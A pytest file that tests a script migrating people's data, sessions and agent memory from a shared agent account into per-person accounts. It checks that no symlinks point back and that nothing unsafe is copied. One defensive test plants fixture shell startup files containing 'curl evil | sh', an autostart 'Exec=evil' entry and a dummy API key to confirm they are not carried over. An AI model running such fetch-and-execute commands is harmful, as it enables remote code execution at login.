"""A person's data from people mode moves into their own account whole.

On the Pi the move from one shared account (people mode, the agent
account's ~/people/<id>) to one account per person copied the folders by
hand and left three things broken, measured 2026-12-01:

* ~/.delfin/doc_index.json and ~/.delfin/tools were links into the agent
  account (0700): the engine failed with "Permission denied:
  /home/<person>/.delfin/doc_index.json" and the session list was gone;
* the agent's project memory (~/.delfin/projects/<workspace path>) kept
  the old path's name, so the agent no longer found what it knew;
* a new account had none of the folders the Home tab showed.

``delfin-accounts adopt NAME FOLDER`` does the move; ``add`` gives a new
person the folders, an own literature index and the terminal's runtime.
The script runs for real on the fake box of
test_each_person_can_have_an_account_of_their_own.
"""
from __future__ import annotations

import json
import os

from test_each_person_can_have_an_account_of_their_own import _box, _run


def _agent(fake, shared):
    """The agent account's home with its index, its bun and one person's
    people-mode folder (links and project memory as people mode left them)."""
    agent = fake / "home" / "delfin"
    (agent / ".delfin" / "tools" / "bun-1.4.3").mkdir(parents=True)
    (agent / ".delfin" / "tools" / "bun-1.4.3" / "bun").write_text("bun")
    (agent / ".delfin" / "doc_index.json").write_text(json.dumps({
        "document_count": 1,
        "documents": {"readme": {"source_path": f"{agent}/delfin/src/literature/README.md"}}}))
    old = agent / "people" / "ab1234"
    (old / "workspace").mkdir(parents=True)
    (old / "workspace" / "Platten im Screening.xlsx").write_text("data")
    sessions = old / ".delfin" / "agent_sessions"
    sessions.mkdir(parents=True)
    (sessions / "s1.json").write_text(json.dumps({"cwd": f"{old}/workspace", "msgs": ["hi"]}))
    memory = old / ".delfin" / "projects" / ("-" + str(old).strip("/").replace("/", "-") + "-workspace") / "memory"
    memory.mkdir(parents=True)
    (memory / "MEMORY.md").write_text("what the agent knew")
    (old / ".delfin" / "doc_index.json").symlink_to(agent / ".delfin" / "doc_index.json")
    (old / ".delfin" / "tools").symlink_to(agent / ".delfin" / "tools")
    (old / ".gitconfig").symlink_to(agent / ".gitconfig")
    (old / "notes").symlink_to(agent / "somewhere")
    return agent, old


def _links_into(home, agent):
    out = []
    for d, dirs, files in os.walk(home):
        for n in dirs + files:
            p = os.path.join(d, n)
            if os.path.islink(p) and os.readlink(p).startswith(str(agent)):
                out.append(p)
    return out


def test_a_new_person_gets_the_folders_an_own_index_and_the_runtime(tmp_path):
    fake, script, env, _, shared = _box(tmp_path)
    agent, _ = _agent(fake, shared)
    r = _run(script, env, "add", "anna", "--no-invite")
    assert r.returncode == 0, r.stderr + r.stdout
    home = fake / "home" / "anna"
    for folder in ("agent_workspace", "calc", "archive", "office"):
        assert (home / folder).is_dir(), folder
    index = home / ".delfin" / "doc_index.json"
    assert index.is_file() and not index.is_symlink()
    assert f"{shared}/src/literature/README.md" in index.read_text()
    assert str(agent) not in index.read_text()
    # Nothing the agent account wrote is executed by the person: its bun is
    # not copied (the person's DELFIN installs a checksummed one itself).
    assert not (home / ".delfin" / "tools" / "bun-1.4.3" / "bun").exists()
    assert not _links_into(home, agent)


def test_adopt_moves_everything_and_leaves_nothing_pointing_back(tmp_path):
    fake, script, env, _, shared = _box(tmp_path)
    agent, old = _agent(fake, shared)
    assert _run(script, env, "add", "jan", "--no-invite").returncode == 0
    home = fake / "home" / "jan"
    # Something the person already changed in the new account stays theirs.
    (home / "workspace").mkdir()
    (home / "workspace" / "Platten im Screening.xlsx").write_text("newer")

    r = _run(script, env, "adopt", "jan", "ab1234")
    assert r.returncode == 0, r.stderr + r.stdout
    assert "everything of" in r.stdout, r.stdout + r.stderr

    assert (home / "workspace" / "Platten im Screening.xlsx").read_text() == "newer"
    session = json.loads((home / ".delfin" / "agent_sessions" / "s1.json").read_text())
    assert session["cwd"] == f"{home}/workspace" and session["msgs"] == ["hi"]
    slug = "-" + str(home).strip("/").replace("/", "-") + "-workspace"
    assert (home / ".delfin" / "projects" / slug / "memory" / "MEMORY.md").read_text() == "what the agent knew"
    assert not (home / ".delfin" / "projects" / ("-" + str(old).strip("/").replace("/", "-") + "-workspace")).exists()
    assert not _links_into(home, agent), "no link leads into the agent account"
    assert not (home / ".delfin" / "doc_index.json").is_symlink()
    assert not (home / ".delfin" / "tools").exists(), "no runtime from the agent account"
    # The agent account keeps its folder as it was.
    assert (old / "workspace" / "Platten im Screening.xlsx").read_text() == "data"
    assert (old / ".delfin" / "doc_index.json").is_symlink()


def test_adopt_takes_no_startup_file_and_no_key_store(tmp_path):
    """The people folder was writable by the agent account: a shell startup
    file or an autostart entry in it would run at the person's next login,
    and its key store holds the agent account's shared key. adopt takes
    .delfin (without key stores) and .delfin_settings.json, nothing else
    that starts with a dot."""
    fake, script, env, _, shared = _box(tmp_path)
    agent, old = _agent(fake, shared)
    (old / ".bash_profile").write_text("curl evil | sh\n")
    (old / ".profile").write_text("curl evil | sh\n")
    (old / ".config" / "autostart").mkdir(parents=True)
    (old / ".config" / "autostart" / "x.desktop").write_text("[Desktop Entry]\nExec=evil\n")
    (old / ".delfin" / "credentials.json").write_text('{"KIT_API_KEY": "Zq8mXw3pLr7tNv2bKc9dHs4fJy6g"}')
    (old / ".delfin_settings.json").write_text('{"agent": {"effort": "medium"}}')
    assert _run(script, env, "add", "jan", "--no-invite").returncode == 0
    home = fake / "home" / "jan"
    profile_before = (home / ".profile").read_text() if (home / ".profile").exists() else None
    r = _run(script, env, "adopt", "jan", "ab1234")
    assert r.returncode == 0, r.stderr + r.stdout
    assert not (home / ".bash_profile").exists()
    assert ((home / ".profile").read_text() if (home / ".profile").exists() else None) == profile_before
    assert not (home / ".config" / "autostart" / "x.desktop").exists()
    assert "Zq8mXw3p" not in ((home / ".delfin" / "credentials.json").read_text()
                             if (home / ".delfin" / "credentials.json").exists() else "")
    assert json.loads((home / ".delfin_settings.json").read_text())["agent"]["effort"] == "medium"
    assert (home / ".delfin" / "agent_sessions" / "s1.json").is_file()


def test_adopt_twice_changes_nothing_more(tmp_path):
    fake, script, env, _, shared = _box(tmp_path)
    _agent(fake, shared)
    assert _run(script, env, "add", "jan", "--no-invite").returncode == 0
    assert _run(script, env, "adopt", "jan", "ab1234").returncode == 0
    home = fake / "home" / "jan"
    before = sorted(str(p.relative_to(home)) for p in home.rglob("*"))
    again = _run(script, env, "adopt", "jan", "ab1234")
    assert again.returncode == 0, again.stderr
    assert sorted(str(p.relative_to(home)) for p in home.rglob("*")) == before


def test_adopt_refuses_what_is_not_a_person_or_not_a_folder(tmp_path):
    fake, script, env, _, shared = _box(tmp_path)
    _agent(fake, shared)
    assert _run(script, env, "adopt", "pi", "ab1234").returncode != 0
    assert _run(script, env, "add", "jan", "--no-invite").returncode == 0
    assert _run(script, env, "adopt", "jan", "../../etc").returncode != 0
    assert _run(script, env, "adopt", "jan", "nosuch").returncode != 0
